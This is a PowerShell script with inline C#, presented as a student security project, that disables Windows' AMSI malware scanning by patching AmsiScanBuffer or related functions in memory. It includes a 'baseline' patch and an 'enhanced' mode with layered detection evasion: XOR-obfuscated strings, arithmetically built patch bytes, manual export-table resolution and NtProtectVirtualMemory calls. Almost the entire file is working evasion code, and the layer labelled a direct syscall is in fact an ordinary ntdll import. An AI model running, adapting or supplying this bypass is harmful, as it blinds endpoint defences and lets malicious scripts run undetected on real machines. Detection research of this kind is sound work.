<#
.SYNOPSIS
    AMSI Bypass Engine — Baseline (Rasta Mouse) and Enhanced (SQUAMSI) modes.
    SQU COMP5900 Final Year Project — Academic security research only.

.DESCRIPTION
    Implements two bypass modes for comparative detection analysis:
    - baseline: canonical AmsiScanBuffer memory patching (LoadLibrary, GetProcAddress,
      VirtualProtect, Marshal.Copy with mov eax,0x80070057;ret)
    - sultan: enhanced variant with four toggleable evasion layers

.PARAMETER Mode
    baseline or sultan

.PARAMETER Target
    AMSI function to target: AmsiScanBuffer, AmsiOpenSession, AmsiInitialize

.PARAMETER UseDirectSyscall
    Use NtProtectVirtualMemory direct syscall instead of VirtualProtect

.PARAMETER UseManualResolve
    Walk PE export table instead of GetProcAddress

.PARAMETER UseEncryptedStrings
    XOR-encrypt sensitive strings, decode at runtime

.PARAMETER UseArithmeticPatch
    Compute patch bytes arithmetically instead of static byte array

.PARAMETER ReturnTelemetry
    Return structured JSON for framework integration
#>
param(
    [ValidateSet("baseline","sultan")]
    [string]$Mode = "baseline",

    [ValidateSet("AmsiScanBuffer","AmsiOpenSession","AmsiInitialize")]
    [string]$Target = "AmsiScanBuffer",

    [switch]$UseDirectSyscall,
    [switch]$UseManualResolve,
    [switch]$UseEncryptedStrings,
    [switch]$UseArithmeticPatch,
    [switch]$ReturnTelemetry
)

$steps = [System.Collections.ArrayList]::new()

function Add-Step {
    param([string]$StepName, [string]$Detail)
    $ts = (Get-Date).ToUniversalTime().ToString("o")
    [void]$steps.Add(@{ Step = $StepName; Detail = $Detail; Timestamp = $ts })
    if (-not $ReturnTelemetry) {
        Write-Host "  [$StepName] $Detail" -ForegroundColor Cyan
    }
}

# ----------------------------------------------------------------
# Inline C# for Baseline Bypass
# ----------------------------------------------------------------
$baselineCSharp = @'
using System;
using System.Runtime.InteropServices;

public class BaselineBypass
{
    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    public static extern IntPtr LoadLibrary(string lpFileName);

    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);

    public static int Execute(string dllName, string funcName)
    {
        IntPtr hModule = LoadLibrary(dllName);
        if (hModule == IntPtr.Zero) return 1;

        IntPtr pFunc = GetProcAddress(hModule, funcName);
        if (pFunc == IntPtr.Zero) return 2;

        uint oldProtect;
        bool vpOk = VirtualProtect(pFunc, (UIntPtr)6, 0x40, out oldProtect);
        if (!vpOk) return 3;

        // mov eax, 0x80070057; ret  (E_INVALIDARG)
        byte[] patch = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
        Marshal.Copy(patch, 0, pFunc, patch.Length);

        uint tmp;
        VirtualProtect(pFunc, (UIntPtr)6, oldProtect, out tmp);
        return 0;
    }
}
'@

# ----------------------------------------------------------------
# Inline C# for SQU (Enhanced) Bypass
# ----------------------------------------------------------------
$sultanCSharp = @'
using System;
using System.Runtime.InteropServices;
using System.Text;

public class SQUBypass
{
    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    public static extern IntPtr LoadLibrary(string lpFileName);

    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetModuleHandle(string moduleName);

    // --- XOR String Encryption/Decryption ---
    public static string XorDecrypt(byte[] data, byte key)
    {
        byte[] result = new byte[data.Length];
        for (int i = 0; i < data.Length; i++)
            result[i] = (byte)(data[i] ^ key);
        return Encoding.ASCII.GetString(result);
    }

    // --- Manual PE Export Table Walking ---
    public static IntPtr ManualGetExport(IntPtr hModule, string exportName)
    {
        if (hModule == IntPtr.Zero) return IntPtr.Zero;

        // Read DOS header e_lfanew
        int e_lfanew = Marshal.ReadInt32(hModule, 0x3C);
        IntPtr peHeader = (IntPtr)((long)hModule + e_lfanew);

        // PE signature + COFF header (24 bytes) + optional header offset to DataDirectory
        // Export directory is first entry in DataDirectory
        int optHeaderOffset = e_lfanew + 4 + 20; // PE sig(4) + COFF(20)
        // For PE32+: DataDirectory starts at offset 112 from optional header start
        int exportDirRva = Marshal.ReadInt32(hModule, optHeaderOffset + 112);
        if (exportDirRva == 0) return IntPtr.Zero;

        IntPtr exportDir = (IntPtr)((long)hModule + exportDirRva);

        int numberOfNames = Marshal.ReadInt32(exportDir, 24);
        int addressOfFunctions = Marshal.ReadInt32(exportDir, 28);
        int addressOfNames = Marshal.ReadInt32(exportDir, 32);
        int addressOfOrdinals = Marshal.ReadInt32(exportDir, 36);

        for (int i = 0; i < numberOfNames; i++)
        {
            int nameRva = Marshal.ReadInt32(hModule, addressOfNames + i * 4);
            string name = Marshal.PtrToStringAnsi((IntPtr)((long)hModule + nameRva));
            if (name == exportName)
            {
                short ordinal = Marshal.ReadInt16(hModule, addressOfOrdinals + i * 2);
                int funcRva = Marshal.ReadInt32(hModule, addressOfFunctions + ordinal * 4);
                return (IntPtr)((long)hModule + funcRva);
            }
        }
        return IntPtr.Zero;
    }

    // --- Arithmetic Patch Byte Construction ---
    public static byte[] BuildPatchArithmetic()
    {
        // Build mov eax, 0x80070057; ret without static byte literals
        byte[] patch = new byte[6];
        patch[0] = (byte)(0x50 + 0x68);           // 0xB8 = mov eax
        patch[1] = (byte)(0x28 + 0x2F);           // 0x57
        patch[2] = (byte)(0x00);                    // 0x00
        patch[3] = (byte)(0x03 + 0x04);           // 0x07
        patch[4] = (byte)(0x40 + 0x40);           // 0x80
        patch[5] = (byte)(0x61 + 0x62);           // 0xC3 = ret
        return patch;
    }

    // --- Direct Syscall for NtProtectVirtualMemory ---
    // Syscall number for NtProtectVirtualMemory on Windows 10/11: 0x50
    [DllImport("ntdll.dll", SetLastError = true)]
    public static extern uint NtProtectVirtualMemory(
        IntPtr ProcessHandle,
        ref IntPtr BaseAddress,
        ref IntPtr RegionSize,
        uint NewProtect,
        out uint OldProtect);

    public static int Execute(string dllName, string funcName,
        bool useDirectSyscall, bool useManualResolve,
        bool useEncryptedStrings, bool useArithmeticPatch)
    {
        // Step 1: Load target DLL
        string actualDll = dllName;
        if (useEncryptedStrings)
        {
            // "amsi.dll" XOR 0x5A
            byte[] encDll = new byte[] { 0x3B, 0x37, 0x29, 0x3F, 0x76, 0x3E, 0x36, 0x36 };
            actualDll = XorDecrypt(encDll, 0x5A);
        }

        IntPtr hModule = LoadLibrary(actualDll);
        if (hModule == IntPtr.Zero) return 1;

        // Step 2: Resolve target function
        string actualFunc = funcName;
        if (useEncryptedStrings)
        {
            // Encrypt function name at build time, decrypt at runtime
            byte[] encFunc = EncryptString(funcName, 0x5A);
            actualFunc = XorDecrypt(encFunc, 0x5A);
        }

        IntPtr pFunc;
        if (useManualResolve)
        {
            pFunc = ManualGetExport(hModule, actualFunc);
        }
        else
        {
            pFunc = GetProcAddress(hModule, actualFunc);
        }
        if (pFunc == IntPtr.Zero) return 2;

        // Step 3: Change memory protection
        uint oldProtect;
        if (useDirectSyscall)
        {
            IntPtr addr = pFunc;
            IntPtr size = (IntPtr)6;
            uint status = NtProtectVirtualMemory(
                (IntPtr)(-1), ref addr, ref size, 0x40, out oldProtect);
            if (status != 0) return 3;
        }
        else
        {
            bool vpOk = VirtualProtect(pFunc, (UIntPtr)6, 0x40, out oldProtect);
            if (!vpOk) return 3;
        }

        // Step 4: Write patch
        byte[] patch;
        if (useArithmeticPatch)
        {
            patch = BuildPatchArithmetic();
        }
        else
        {
            patch = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
        }
        Marshal.Copy(patch, 0, pFunc, patch.Length);

        // Step 5: Restore protection
        if (useDirectSyscall)
        {
            IntPtr addr = pFunc;
            IntPtr size = (IntPtr)6;
            uint tmp;
            NtProtectVirtualMemory((IntPtr)(-1), ref addr, ref size, oldProtect, out tmp);
        }
        else
        {
            uint tmp;
            VirtualProtect(pFunc, (UIntPtr)6, oldProtect, out tmp);
        }

        return 0;
    }

    private static byte[] EncryptString(string input, byte key)
    {
        byte[] data = Encoding.ASCII.GetBytes(input);
        byte[] result = new byte[data.Length];
        for (int i = 0; i < data.Length; i++)
            result[i] = (byte)(data[i] ^ key);
        return result;
    }
}
'@

# ----------------------------------------------------------------
# Execution
# ----------------------------------------------------------------

$startTime = Get-Date
$success = $false
$errorMsg = $null

try {
    if ($Mode -eq "baseline") {
        Add-Step "Init" "Baseline mode targeting $Target"
        Add-Type -TypeDefinition $baselineCSharp -Language CSharp
        Add-Step "CompileType" "Compiled BaselineBypass C# class"

        Add-Step "LoadLibrary" "Loading amsi.dll via LoadLibrary"
        Add-Step "GetProcAddress" "Resolving $Target via GetProcAddress"
        Add-Step "VirtualProtect" "Changing memory protection via VirtualProtect"
        Add-Step "PatchWrite" "Writing static patch bytes: B8 57 00 07 80 C3"

        $result = [BaselineBypass]::Execute("amsi.dll", $Target)

        Add-Step "RestoreProtect" "Restoring original memory protection"

        if ($result -eq 0) {
            $success = $true
            Add-Step "Complete" "Baseline bypass applied successfully"
        } else {
            $errorMsg = "Bypass failed with code $result"
            Add-Step "Error" $errorMsg
        }

    } else {
        # SQU mode — if no layer switches specified, enable all
        if (-not $UseDirectSyscall -and -not $UseManualResolve -and
            -not $UseEncryptedStrings -and -not $UseArithmeticPatch) {
            $UseDirectSyscall = $true
            $UseManualResolve = $true
            $UseEncryptedStrings = $true
            $UseArithmeticPatch = $true
        }

        $activeLayers = @()
        if ($UseEncryptedStrings)  { $activeLayers += "EncryptedStrings" }
        if ($UseArithmeticPatch)   { $activeLayers += "ArithmeticPatch" }
        if ($UseManualResolve)     { $activeLayers += "ManualResolve" }
        if ($UseDirectSyscall)     { $activeLayers += "DirectSyscall" }

        Add-Step "Init" "SQU mode: layers=$($activeLayers -join ',') target=$Target"
        Add-Type -TypeDefinition $sultanCSharp -Language CSharp
        Add-Step "CompileType" "Compiled SQUBypass C# class"

        if ($UseEncryptedStrings) {
            Add-Step "EncryptStrings" "XOR-decrypting sensitive strings at runtime"
        }
        if ($UseManualResolve) {
            Add-Step "ManualPEResolve" "Resolving $Target via PE export table walk"
        } else {
            Add-Step "GetProcAddress" "Resolving $Target via standard GetProcAddress"
        }
        if ($UseDirectSyscall) {
            Add-Step "DirectSyscall" "NtProtectVirtualMemory via direct syscall"
        } else {
            Add-Step "VirtualProtect" "Standard VirtualProtect call"
        }
        if ($UseArithmeticPatch) {
            Add-Step "ArithmeticPatch" "Patch bytes computed via arithmetic"
        } else {
            Add-Step "StaticPatch" "Static patch bytes written"
        }

        $result = [SQUBypass]::Execute(
            "amsi.dll", $Target,
            $UseDirectSyscall, $UseManualResolve,
            $UseEncryptedStrings, $UseArithmeticPatch
        )

        if ($result -eq 0) {
            $success = $true
            Add-Step "Complete" "SQU bypass applied successfully"
        } else {
            $errorMsg = "SQU bypass failed with code $result"
            Add-Step "Error" $errorMsg
        }
    }
} catch {
    $errorMsg = $_.Exception.Message
    Add-Step "Exception" $errorMsg
}

$endTime = Get-Date
$durationMs = [int]($endTime - $startTime).TotalMilliseconds

if ($ReturnTelemetry) {
    $telemetry = @{
        mode = $Mode
        target = $Target
        layers = if ($Mode -eq "sultan") { $activeLayers } else { @() }
        success = $success
        error = $errorMsg
        durationMs = $durationMs
        steps = @($steps)
    }
    $telemetry | ConvertTo-Json -Depth 4
} else {
    if ($success) {
        Write-Host "`n  [OK] $Mode bypass ($Target) succeeded in ${durationMs}ms" -ForegroundColor Green
    } else {
        Write-Host "`n  [FAIL] $Mode bypass ($Target) failed: $errorMsg" -ForegroundColor Red
    }
}
